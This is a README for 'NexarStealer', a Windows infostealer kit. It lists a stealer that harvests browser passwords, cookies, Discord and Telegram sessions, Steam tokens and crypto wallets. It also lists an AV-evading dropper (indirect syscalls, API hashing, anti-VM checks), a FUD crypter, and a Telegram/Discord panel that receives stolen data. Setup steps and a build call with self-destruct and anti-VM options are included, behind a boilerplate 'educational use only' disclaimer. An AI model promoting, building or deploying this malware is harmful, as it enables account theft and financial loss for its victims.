# ⚡ NexarStealer (LAXARAT) & FUD Packer Suite

<p align="center">
  <img src="https://img.shields.io/badge/C%2B%2B-17-blue.svg?style=for-the-badge&logo=c%2B%2B" alt="C++17">
  <img src="https://img.shields.io/badge/Node.js-v18%2B-green.svg?style=for-the-badge&logo=node.js" alt="Node.js">
  <img src="https://img.shields.io/badge/PHP-8.x-purple.svg?style=for-the-badge&logo=php" alt="PHP">
  <img src="https://img.shields.io/badge/Platform-Windows-0078D6?style=for-the-badge&logo=windows" alt="Windows">
  <img src="https://img.shields.io/badge/FUD-Evasion-red?style=for-the-badge" alt="FUD Evasion">
</p>

An advanced, multi-threaded, highly-evasive **Windows System Stealer, Stealth Dropper, and FUD (Fully Undetectable) Packer Suite**. This project combines a high-performance C++ payload harvester with an automated remote build engine, a specialized C++ dropper, and a modern Web/Telegram control panel.

> [!WARNING]  
> **This software is created for educational, research, and authorized security testing purposes only.** The author holds no responsibility for any unauthorized usage or damage caused by this software.

---

## 🌟 Key Components

### 1. 🥷 C++ Main Stealer (`src/`)
A multi-threaded, high-performance C++17 agent designed to run in-memory and harvest targeted credentials, browser sessions, and system diagnostics safely and stealthily.
*   **System Profiling**: Gathers extensive hardware, CPU, GPU, RAM, OS details, active process lists, and screenshots.
*   **Browser Data Extraction**: Deep harvesting of Chromium-based browser credentials, cookies, autofills, and histories.
*   **Game Session Harvesting**: Targets Minecraft accounts and dumps active Steam memory tokens/session credentials.
*   **Messengers & Socials**: Steals active Telegram sessions and Discord tokens.
*   **Crypto Scanner**: Dynamically scans for crypto wallet databases and configurations across standard storage paths.
*   **Evasion & Defense**: Integrated anti-analysis checks, self-destruction capabilities, and Microsoft Defender exclusions.

### 2. 🛡️ Advanced Stealth Dropper (`dropper/`)
An evasive C++ delivery mechanism designed to deploy the main payload under the radar of AV/EDR solutions.
*   **API Hashing & Dynamic Resolution**: Traverses the Process Environment Block (PEB) using `djb2` hashing to bypass static import table analysis.
*   **Indirect Syscalls**: Bypasses user-land API hooks to execute processes natively.
*   **Katana-Sharp Anti-VM / Anti-Debug**: Obfuscated hardware-level checks (CPU cores, RAM size, disk space, CPUID hypervisor vendors, MAC address prefixes, ACPI/DSDT registry patterns, and advanced debugger detection).
*   **Plaintext Hiding**: Uses compile-time custom string XOR obfuscation.

### 3. 🔐 FUD Packer & Cipher (`fud/`)
A dedicated crypter/packer utilizing custom payload encryption to bypass static file scanning.
*   **Custom Cipher**: Implements high-entropy custom stream/block encryption (`nexar_cipher.h`) with randomized execution keys.
*   **Entropy Optimization**: Lowers file entropy to mimic legitimate software and avoid heuristic flags.

### 4. 🎛️ NodeJS Web Panel & Telegram Bot (`bot/`)
A centralized Node.js orchestration interface for real-time reporting and dynamic builder control.
*   **Dual-Reporting**: Instant delivery of collected logs, credentials, and screenshots directly to Telegram and Discord.
*   **On-the-fly Customizer**: Manages operator builds and automates custom payload compilation on target systems.

---

## 📂 Project Architecture

```directory
NexarStealer/
├── 📁 bot/               # NodeJS Bot & Panel (Management, .env, builds log)
├── 📁 dropper/           # C++ Stealth Dropper source code (qw.cpp)
├── 📁 fud/               # FUD Packer, Custom Cipher, Stub source (stub.cpp)
├── 📁 src/               # C++ Main Stealer source code & PHP Build Engines
│   ├── main.cpp          # Execution lifecycle orchestrator
│   ├── build_engine.php  # Automated MinGW g++ compilation engine
│   └── dropper_engine.php# Automated Dropper compiler
└── 📄 .gitignore         # Highly optimized repository exclusion rules
```

---

## 🚀 Setup & Deployment

### Prerequisite Environment
*   **Windows Server / Windows 10+** (with MinGW-w64 `g++` compiler installed in `C:\msys64\mingw64\bin\`)
*   **PHP 8.x** (for build engines)
*   **Node.js v18+** (for control panel)

### 1. Setting up the Control Panel
Navigate to the `bot` directory:
```bash
cd bot
npm install
```
Configure your `.env` file:
```env
PORT=3000
DISCORD_WEBHOOK_URL=your_webhook_here
TELEGRAM_BOT_TOKEN=your_bot_token_here
TELEGRAM_CHAT_ID=your_chat_id_here
```
Start the management panel:
```bash
npm start
```

### 2. Compilation with PHP Build Engine
The `src/build_engine.php` automates the C++ compilation. It patches config parameters dynamically inside `config.h` and links the objects:
```php
// Run custom build programmatically
$result = run_kynix_build("operator_1", "output_stealer.exe", [
    'DISCORD_WEBHOOK_URL' => 'https://discord.com/api/webhooks/...',
    'ENABLE_ANTI_VM' => true,
    'ENABLE_SELF_DESTRUCT' => true
]);
```

---

## 🔒 Security & Safe Handling

A professional repository cleaning process has been performed. All temporary files, pre-built binary test executions (`*.exe`, `*.o`), and log files have been archived into a separate `.gitignore`d local folder to prevent any unauthorized binary exposure.

---

## 📄 License & Legal Notice
This project is licensed under the MIT License - see the LICENSE file for details.
**Disclaimer**: This tool is only to be used in authorized penetration tests, security audits, or for educational and defensive analysis. Unauthorized use on networks/systems without explicit permission is strictly illegal.
